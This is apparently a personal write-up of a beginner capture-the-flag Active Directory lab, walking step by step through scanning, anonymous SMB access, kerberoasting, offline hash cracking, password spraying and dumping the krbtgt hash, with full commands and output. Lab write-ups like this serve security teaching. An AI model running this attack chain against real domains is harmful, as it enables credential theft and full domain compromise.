---
created: 2026-12-02
tags:
  - note
  - journal
  - hacksmarter
  - cyberStuff
  - cyber
title: Hacksmarter - MartiniAD
date: 2026-12-02T13:51:28.973Z
lastmod: 2026-12-03T07:48:13.832Z
---
this is my first hacksmarter labs , thanks Tyler for this free event\
first we have to setupt the vpn , follow the nest steps if u need to

link : https://www.hacksmarter.org/courses/8da0b008-7692-4c3f-a861-b7a02a536e7b/take

after u download the ovpn file from the challenge link, go the location wher u download it in terminal, and run `sudo openvpn <your-file>`

```bash
┌──(k㉿kali)-[~]
└─ cd Downloads

┌──(k㉿kali)-[~/Downloads]
└─ sudo openvpn challenge_lab_martin.ovpn
[sudo] password for k:
2026-12-02 15:51:04 DEPRECATED OPTION: --persist-key option ignored. Keys are now always persisted across restarts.
2026-12-02 15:51:04 OpenVPN 2.7.3 x86_64-pc-linux-gnu [SSL (OpenSSL)] [LZO] [LZ4] [EPOLL] [PKCS11] [MH/PKTINFO] [AEAD] [DCO]
2026-12-02 15:51:04 library versions: OpenSSL 3.6.2 7 Apr 2026, LZO 2.10
```

if u set all correctly, u should see a tuun 0 address when u ifconfig:

```bash
┌──(k㉿kali)-[~]
└─ ifconfig

there u will other adresses to 

tun0: flags=209<UP,POINTOPOINT,RUNNING,NOARP>  mtu 1200
        inet 10.200.129.201  netmask 255.255.0.0  destination 10.200.129.201
        unspec 00-00-00-00-00-00-00-00-00-00-00-00-00-00-00-00  txqueuelen 1000 
        RX packets 0  bytes 0 (0.0 B)
        RX errors 0  dropped 0  overruns 0  frame 0
        TX packets 18  bytes 3284 (3.2 KiB)
        TX errors 0  dropped 0 overruns 0  carrier 0  collisions 0
```

start with a rustscan

```
rustscan -a 10.1.62.227 -- -sC -sV
```

-a : scans all the ports\
`--` : wil give the output to nmap\
-sC -sV : will list all the services running on the port and run all the enumeration scripts to enumerate all the possible information of the machine

it will return something like this:

```bash
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Please contribute more quotes to our GitHub https://github.com/rustscan/rustscan

[~] The config file is expected to be at "/home/k/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.29.187:53
Open 10.1.29.187:88
Open 10.1.29.187:139
Open 10.1.29.187:135
Open 10.1.29.187:389
Open 10.1.29.187:445
Open 10.1.29.187:464
Open 10.1.29.187:593
Open 10.1.29.187:636
Open 10.1.29.187:3268
Open 10.1.29.187:3269
Open 10.1.29.187:3389
Open 10.1.29.187:5985
Open 10.1.29.187:9389
Open 10.1.29.187:49664
Open 10.1.29.187:49667
Open 10.1.29.187:49669
Open 10.1.29.187:49670
Open 10.1.29.187:49679
Open 10.1.29.187:49680
Open 10.1.29.187:49699
Open 10.1.29.187:49712
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sC -sV" on ip 10.1.29.187
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-02 16:08 +0200
NSE: Loaded 158 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 16:08
Completed NSE at 16:08, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 16:08
Completed NSE at 16:08, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 16:08
Completed NSE at 16:08, 0.00s elapsed
Initiating Ping Scan at 16:08
Scanning 10.1.29.187 [4 ports]
Completed Ping Scan at 16:08, 0.13s elapsed (1 total hosts)
Initiating Parallel DNS resolution of 1 host. at 16:08
Completed Parallel DNS resolution of 1 host. at 16:08, 0.50s elapsed
DNS resolution of 1 IPs took 0.50s. Mode: Async [#: 2, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, CN: 0]
Initiating SYN Stealth Scan at 16:08
Scanning 10.1.29.187 [22 ports]
Discovered open port 135/tcp on 10.1.29.187
Discovered open port 139/tcp on 10.1.29.187
Discovered open port 464/tcp on 10.1.29.187
Discovered open port 3389/tcp on 10.1.29.187
Discovered open port 9389/tcp on 10.1.29.187
Discovered open port 3269/tcp on 10.1.29.187
Discovered open port 389/tcp on 10.1.29.187
Discovered open port 445/tcp on 10.1.29.187
Discovered open port 49699/tcp on 10.1.29.187
Discovered open port 53/tcp on 10.1.29.187
Discovered open port 5985/tcp on 10.1.29.187
Discovered open port 49669/tcp on 10.1.29.187
Discovered open port 636/tcp on 10.1.29.187
Discovered open port 49670/tcp on 10.1.29.187
Discovered open port 3268/tcp on 10.1.29.187
Discovered open port 49680/tcp on 10.1.29.187
Discovered open port 49664/tcp on 10.1.29.187
Discovered open port 49667/tcp on 10.1.29.187
Discovered open port 88/tcp on 10.1.29.187
Discovered open port 49712/tcp on 10.1.29.187
Discovered open port 593/tcp on 10.1.29.187
Discovered open port 49679/tcp on 10.1.29.187
Completed SYN Stealth Scan at 16:08, 0.27s elapsed (22 total ports)
Initiating Service scan at 16:08
Scanning 22 services on 10.1.29.187
Completed Service scan at 16:09, 55.87s elapsed (22 services on 1 host)
NSE: Script scanning 10.1.29.187.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 16:09
NSE Timing: About 99.97% done; ETC: 16:09 (0:00:00 remaining)
Completed NSE at 16:10, 40.07s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 16:10
Completed NSE at 16:10, 6.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 16:10
Completed NSE at 16:10, 0.00s elapsed
Nmap scan report for 10.1.29.187
Host is up, received echo-reply ttl 126 (0.12s latency).
Scanned at 2026-12-02 16:08:24 EET for 102s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-02 14:08:30Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
| rdp-ntlm-info:
|   Target_Name: DRY
|   NetBIOS_Domain_Name: DRY
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: DRY.MARTINI.BARS
|   DNS_Computer_Name: DC01.DRY.MARTINI.BARS
|   Product_Version: 10.0.26100
|_  System_Time: 2026-12-02T14:09:21+00:00
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.DRY.MARTINI.BARS
| Issuer: commonName=DC01.DRY.MARTINI.BARS
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-01T14:03:30
| Not valid after:  2027-06-02T14:03:30
| MD5:     743a 7e26 6036 16e7 5e2f a44c bc07 902a
| SHA-1:   3398 dd94 05b9 3038 c129 0ba6 2c54 82cc d1e5 507b
| SHA-256: dddb ee84 1512 6873 0408 1418 bba9 6772 855c c62c 78d0 4623 5491 3d11 010e 0ec7
| -----BEGIN CERTIFICATE-----
| MIIC7jCCAdagAwIBAgIQRlcfGH7woKNLprxYa6CLvjANBgkqhkiG9w0BAQsFADAg
| MR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJBUlMwHhcNMjYxMjAxMTQwMzMw
| WhcNMjcwNjAyMTQwMzMwWjAgMR4wHAYDVQQDExVEQzAxLkRSWS5NQVJUSU5JLkJB
| UlMwggEiMA0GCSqGSIb3DQEBAQUAA4IBDwAwggEKAoIBAQC7jsLzyuhrxNQjVgBn
| Kk8kd2R7Ea2SJEcHc2vItSbWHrywqq0HrWyNGqLqTFOQ/oAgCmV7S5oQEkn1W+3h
| OZymnz0iAoHyf7DsmsMb0bl/76p7WJpxq14n+NW8MUj/JnlLUyY9ftsNh0sySHF0
| w2hY26Mu03E7RsBRhHObW2bnvbn8XHVEiYN957kQFXTXht7opeVcXI4eY6zZ+0aH
| qcL7HIQyLVuhMzMCc0h6sXwYj8GcJyCuP/eY/8czuCp2/2qvEOTJZY5HLUhp0olK
| NL6pRQkKkPUJA80/Z0edoF5jhoKR6gfWbS0NgSnrzmIUADvx8sxi5lKts2ZlrF8e
| LeCJAgMBAAGjJDAiMBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1UdDwQEAwIEMDAN
| BgkqhkiG9w0BAQsFAAOCAQEAnlT70OP/heN2QK0VXMHBYKXewBGyHOyu5sVa3+Zp
| 1BmwJlun/4gJDXlLfX68V5dPbm/kn4EBNP6fm8KT8jrcsg+XcGPx7SeYAzxdIDPF
| hPO8JH6uyN7KeuZnyIG3dCtDIvawrHOfz8F5uOMzwlw0YF78/RFWcE11e37PMGhw
| qH63LlImgbd/K1BNQcI3jJIwt8Q9L+De63jE/DnzCjZcqVxE3RtDoYKE/gf3Fa+s
| /+rmZ+HolMEVuH11XF9McdYsmZIpW5IY+JQXXsFsjWBcAz3iDO1OHzmLfglmPfvy
| kWbs6x3LMF1oVcCG7foa81XrLqWd8GLIyH8HzbEKnPQ+3A==
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49679/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49680/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49699/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49712/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3389-TCP:V=7.99%I=7%D=12/2%Time=6B102663%P=x86_64-pc-linux-gnu%r(Te
SF:rminalServerCookie,13,"\x03\0\0\x13\x0e\xd0\0\0\x124\0\x02\?\x08\0\x02\
SF:0\0\0");
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-02T14:09:25
|_  start_date: N/A
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
|_clock-skew: mean: 0s, deviation: 0s, median: 0s
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 5958/tcp): CLEAN (Timeout)
|   Check 2 (port 19921/tcp): CLEAN (Timeout)
|   Check 3 (port 40915/udp): CLEAN (Timeout)
|   Check 4 (port 38928/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked

NSE: Script Post-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 16:10
Completed NSE at 16:10, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 16:10
Completed NSE at 16:10, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 16:10
Completed NSE at 16:10, 0.00s elapsed
Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 103.18 seconds
           Raw packets sent: 26 (1.120KB) | Rcvd: 23 (996B)
```

basic ports for domain controller opened like 53 , dns , kerberos on 88 , 389 ldap etc

the ldap banned return us some domains to add to /etc/hosts

run `sudo cat /etc/hosts` then and the copy paste the domains with your ip address\
![](/images/blog-ul-meu/static/Pasted%20image%2020261202162159.png)\
should look something like this\
after that `CTRL + S` and `CTRL + X ` to exit nano

now we can start the AD attack, run

```bash
nxc smb <your_IP> -u 'anonymous' -p '' --shares
```

should return something like this:

```bash
[*] Copying default configuration file
SMB         10.1.29.187     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.29.187     445    DC01             [+] DRY.MARTINI.BARS\anonymous: (Guest)
SMB         10.1.29.187     445    DC01             [*] Enumerated shares
SMB         10.1.29.187     445    DC01             Share           Permissions     Remark
SMB         10.1.29.187     445    DC01             -----           -----------     ------
SMB         10.1.29.187     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.29.187     445    DC01             C$                              Default share
SMB         10.1.29.187     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.29.187     445    DC01             NETLOGON                        Logon server share
SMB         10.1.29.187     445    DC01             notes           READ,WRITE
SMB         10.1.29.187     445    DC01             SYSVOL                          Logon server share
```

cool , these means that the guest account is linked to the anonymous login , which gets us READ and WRITE on a NOTES share and READ on IPC$. 
Notes and IPC$ are nonstandard shares which are worth following

now we can run smbclient with the  anonymous user

```bash
┌──(k㉿kali)-[~/Downloads]
└─ smbclient //$IP/notes -U anonymous%

Try "help" to get a list of possible commands.
smb: \> dir
  .                                   D        0  Wed Dec  2 16:24:24 2026
  ..                                DHS        0  Sat Jan 17 18:38:33 2026
  notes.txt                           A      129  Sat Jan 17 18:38:47 2026

		7731967 blocks of size 4096. 1650461 blocks available
smb: \> get notes.txt
getting file \notes.txt of size 129 as notes.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> ^C

┌──(k㉿kali)-[~/Downloads]
└─ cat notes.txt
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
[REDACTERD]:*[SOLVE_FOR_YOURSELF]*
┌──(k㉿kali)-[~/Downloads]
└─
```

cool and we receive finally some cred

> as Tyler said, may seems to simple to receive the creds from a simple .txt file , but this is a simple beginner friendly room , and even in real situation some lazy user may store their passwords in a random file

using the new account we receive access to the following shares

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc smb $IP -u 'creds' -p 'creds' --shares
SMB         10.1.29.187     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.29.187     445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini*
SMB         10.1.29.187     445    DC01             [*] Enumerated shares
SMB         10.1.29.187     445    DC01             Share           Permissions     Remark
SMB         10.1.29.187     445    DC01             -----           -----------     ------
SMB         10.1.29.187     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.29.187     445    DC01             C$                              Default share
SMB         10.1.29.187     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.29.187     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.29.187     445    DC01             notes           READ,WRITE
SMB         10.1.29.187     445    DC01             SYSVOL          READ            Logon server share
```

now we will use the same credentials to map the connections into bloodhound

> bloodhound is a mapping tool used to log the connections between different users in a Active Directory environment

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc ldap $IP -u 'creds' -p 'creds' --bloodhound --collection All --dns-server $IP
LDAP        10.1.29.187     389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
LDAP        10.1.29.187     389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini*
LDAP        10.1.29.187     389    DC01             [-] ⚠️  Configuration Issue Detected ⚠️
LDAP        10.1.29.187     389    DC01             [-] Your configuration has BloodHound-CE enabled, but the regular BloodHound package is installed. Modify your /home/k/.nxc/nxc.conf config file or follow the instructions:
LDAP        10.1.29.187     389    DC01             [-] Please run the following commands to fix this:
LDAP        10.1.29.187     389    DC01             [-] poetry remove bloodhound-ce   # poetry falsely recognizes bloodhound-ce as a the old bloodhound package
LDAP        10.1.29.187     389    DC01             [-] poetry add bloodhound-ce
LDAP        10.1.29.187     389    DC01             [-]
LDAP        10.1.29.187     389    DC01             [-] Or if you installed with pipx:
LDAP        10.1.29.187     389    DC01             [-] pipx runpip netexec uninstall -y bloodhound
LDAP        10.1.29.187     389    DC01             [-] pipx inject netexec bloodhound-ce --force
```

it didn't work , probably because of the configuration of LDAPs\
lets try to perform a kerberoasting attack

> a kerberosting attack is when we try to deduce the service account password out of a TGS ticket,\
> since the TGS ticket is encrypted using the service account password, we can download the hash and try on our own machine to crack the hash , offline.\
> idk how much you understand from my explanation, here u have a more detailed article to kerberoasting [link](https://www.crowdstrike.com/en-us/cybersecurity-101/cyberattacks/kerberoasting/) and here to how AD(active directory) works [link](https://cruciallogics.com/blog/active-directory/) .

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc ldap $IP -u 'mprice' -p '*martini*' --kerberoasting output.txt --dns-server $IP
LDAP        10.1.29.187     389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:Enforced) (channel binding:No TLS cert)
LDAP        10.1.29.187     389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini*
LDAP        10.1.29.187     389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.1.29.187     389    DC01             [*] Total of records returned 1
LDAP        10.1.29.187     389    DC01             [*] sAMAccountName: ATHENA_SVC, memberOf: ['CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS', 'CN=Remote Desktop Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS'], pwdLastSet: 2026-01-20 20:20:32.856622, lastLogon: <never>
LDAP        10.1.29.187     389    DC01             $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$DRY.MARTINI.BARS\ATHENA_SVC*$b9271515a2390cad2afe49c2fd6c6472$101197b0c5640dac1cc5b0bcdfeb2f10a187685c19eceb699cf822c99ad7481c29412b5c61298c8af4b3ba1d587364c44637bc1152b18480ebd25bf5252c0c68bc6ce224f8fa35121abc31da283bea2eb57f51eaef31b4b7478241e804edb17af314a14cf65a1ff3a8ebede088076d37b6f17485696e3ec0d59171297b0ff829397de9f318fa45e8f5a452dbe0aa2a867b38688c2f572850e80a6de2620771cc9408ad5d629986f6bdaced8667cc6651539b57c33a6e3dacb56dd6497e2880570849eb3273a75b8614e83947a38098d55ef544723a8727bcc5ff3658a01be5ae35870b539b88930e891877a15366419527a3a3ed1fbf311bb21e492c0aebd684e0bd08f89f5decdb3922b0667c42010451e5e04e4795bad95c87b5b908f80fea418d5ee2764be7efacd31c743c45a427e21106380be64000332856b213e97b2113db76a1c424973cd8e9537be404b09a05bad0bf91a4afcecbe75794c8cea408f9ef84e6881a99aeb09d31f9c4ac3dd9b797be31167bb1db8fe8facf35d16137e91ad28ec135d0e740eb88734a5429bd984ae38c83bd3979e3388438bdfe017189e61a54c7534926b3e199eba48e91b3783f9e687d208020c6f00223adc6fa5ad29601d4e63ca77afc0a20a1ffe9709e2de52c131e429c4d24d7a47861cf72415efdd4e39dbb9fd67036301affafa492c0a1bcb0c9315dbae6981568002ddfc282f654660c8a2fb233649e369c2ce36191eacbcf4abfc9ae87d9032546f678be867446f559889c8705135fc12286ea5729f437c4f5b58b8257758e7e991ca8ec066be712fbd779a5594b9021f1de057a3d1a82daae085520a48ac12178cc3e1c7da3ab35d460545924df259cda8004d9d6044bd16768cb94c38bb5a9ece99de808954f87affdc48b3fa279e5d1ef5fe9ca4677beea79e295cb86327103ec69ea004bb3388dc6e0baf002f10739597b3b7f0813af768fae8c64b9a166ef206e7f10c8d5b940eb0d7e4513353eb8ac87d3f36512133cbbbaf66ab24c14079ca2a72837617899f3b961716f1ec06d84cc1eb1f13bfe86296308f1d70a16bd3ca2ef6c4a9ed4ddd154c3c100e183139c6ccd274a86284d2956b3f593ef0feda15b58eeab48d34b792040047b75622b927839124252ff1636ece692480b3888764c497b46b0a6fb85eb6b02786d08df2b0dbe5d8aa1bda1908a0278920ef247e2f613b1609b45a01197e46093b4eb16344f37207db24b5c58fbe20022d07e18107de2f0fba52f936db3abcb610b97dbdd3dcfc6ef082a840e6279985cb6c3d564eaf22c38536ca861e2fd4e07cfc0441af68345b88fa58bd714a9d0bc3e329af9abdce4aa4da2f9340fcbe3699ba0fe4816c5efe9bfb2dd4dcc23ef5e5db84d20b6b1c390796d7a2d7515c95d22688a220bc7fe396dbb2c4c9ef47e8804ca9b4dac77c86312be4b7f397ec50b4ff3722f1cfd54d984b9263c845b4bdac1ed33db8a07a068b55eeca8d6898b947a707a0c25
```

and now we receive a hash to crack offline\
lets try with john and rockyou.txt

```bash
┌──(k㉿kali)-[~/Downloads]
└─ john output.txt --wordlist=/usr/share/wordlists/rockyou.txt

Using default input encoding: UTF-8
Loaded 1 password hash (krb5tgs, Kerberos 5 TGS etype 23 [MD4 HMAC-MD5 RC4])
Will run 12 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
1dirtymartini    (?)
1g 0:00:00:02 DONE (2026-12-02 16:46) 0.4405g/s 5736Kp/s 5736Kc/s 5736KC/s 1elexus..1damnshit
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

and we receive  `1dirtymartini` forr `ATHNE_SVC` , lets inspect the shares

```bash

┌──(k㉿kali)-[~/Downloads]
└─ nxc smb $IP -u 'ATHENA_SVC' -p '1dirtymartini' --shares

SMB         10.1.29.187     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.29.187     445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
SMB         10.1.29.187     445    DC01             [*] Enumerated shares
SMB         10.1.29.187     445    DC01             Share           Permissions     Remark
SMB         10.1.29.187     445    DC01             -----           -----------     ------
SMB         10.1.29.187     445    DC01             ADMIN$                          Remote Admin
SMB         10.1.29.187     445    DC01             C$                              Default share
SMB         10.1.29.187     445    DC01             IPC$            READ            Remote IPC
SMB         10.1.29.187     445    DC01             NETLOGON        READ            Logon server share
SMB         10.1.29.187     445    DC01             notes           READ,WRITE
SMB         10.1.29.187     445    DC01             SYSVOL          READ            Logon server share
```

cool , now we pull the domain user list with NetExec to construct a target list

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc smb $IP -u 'ATHENA_SVC' -p '1dirtymartini' --users
SMB         10.1.29.187     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.29.187     445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
SMB         10.1.29.187     445    DC01             -Username-                    -Last PW Set-       -BadPW- -Description-
SMB         10.1.29.187     445    DC01             Administrator                 2026-01-12 16:00:19 0       Built-in account for administering the computer/domain
SMB         10.1.29.187     445    DC01             Guest                         <never>             0       Built-in account for guest access to the computer/domain
SMB         10.1.29.187     445    DC01             krbtgt                        2026-01-17 01:19:20 0       Key Distribution Center Service Account
SMB         10.1.29.187     445    DC01             mprice                        2026-01-17 16:40:55 0
SMB         10.1.29.187     445    DC01             athena.t0                     2026-01-20 18:20:44 0
SMB         10.1.29.187     445    DC01             ATHENA_SVC                    2026-01-20 18:20:32 0
SMB         10.1.29.187     445    DC01             [*] Enumerated 6 local users: DRY

```

save the six users to a users.txt file

```
Administrator
Guest
krbtgt
mprice
athena.t0
ATHENA_SVC
```

now we try to password spray

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc smb $IP -u users.txt -p '1dirtymartini' --continue-on-success --dns-server $IP
SMB         10.1.29.187     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.29.187     445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.29.187     445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.29.187     445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.29.187     445    DC01             [-] Connection Error: The NETBIOS connection with the remote host timed out.
SMB         10.1.29.187     445    DC01             [-] Error checking if user is admin on 10.1.29.187: The NETBIOS connection with the remote host timed out.
SMB         10.1.29.187     445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini
SMB         10.1.29.187     445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
```

and we receive positive for athena.t0\
we can now take the hash and compete the cool

```bash
┌──(k㉿kali)-[~/Downloads]
└─ nxc smb $IP -u 'athena.t0' -p '1dirtymartini' --ntds --user krbtgt
SMB         10.1.29.187     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:None)
SMB         10.1.29.187     445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
SMB         10.1.29.187     445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.1.29.187     445    DC01             krbtgt:[REDACTED]:::
SMB         10.1.29.187     445    DC01             [+] Dumped 1 NTDS hashes to /home/k/.nxc/logs/ntds/DC01_10.1.29.187_2026-12-03_090537.ntds of which 1 were added to the database
SMB         10.1.29.187     445    DC01             [*] To extract only enabled accounts from the output file, run the following command:
SMB         10.1.29.187     445    DC01             [*] grep -iv disabled /home/k/.nxc/logs/ntds/DC01_10.1.29.187_2026-12-03_090537.ntds | cut -d ':' -f1


```

done , very cool room , thanks again [Tyler](https://www.youtube.com/@TylerRamsbey) for this event
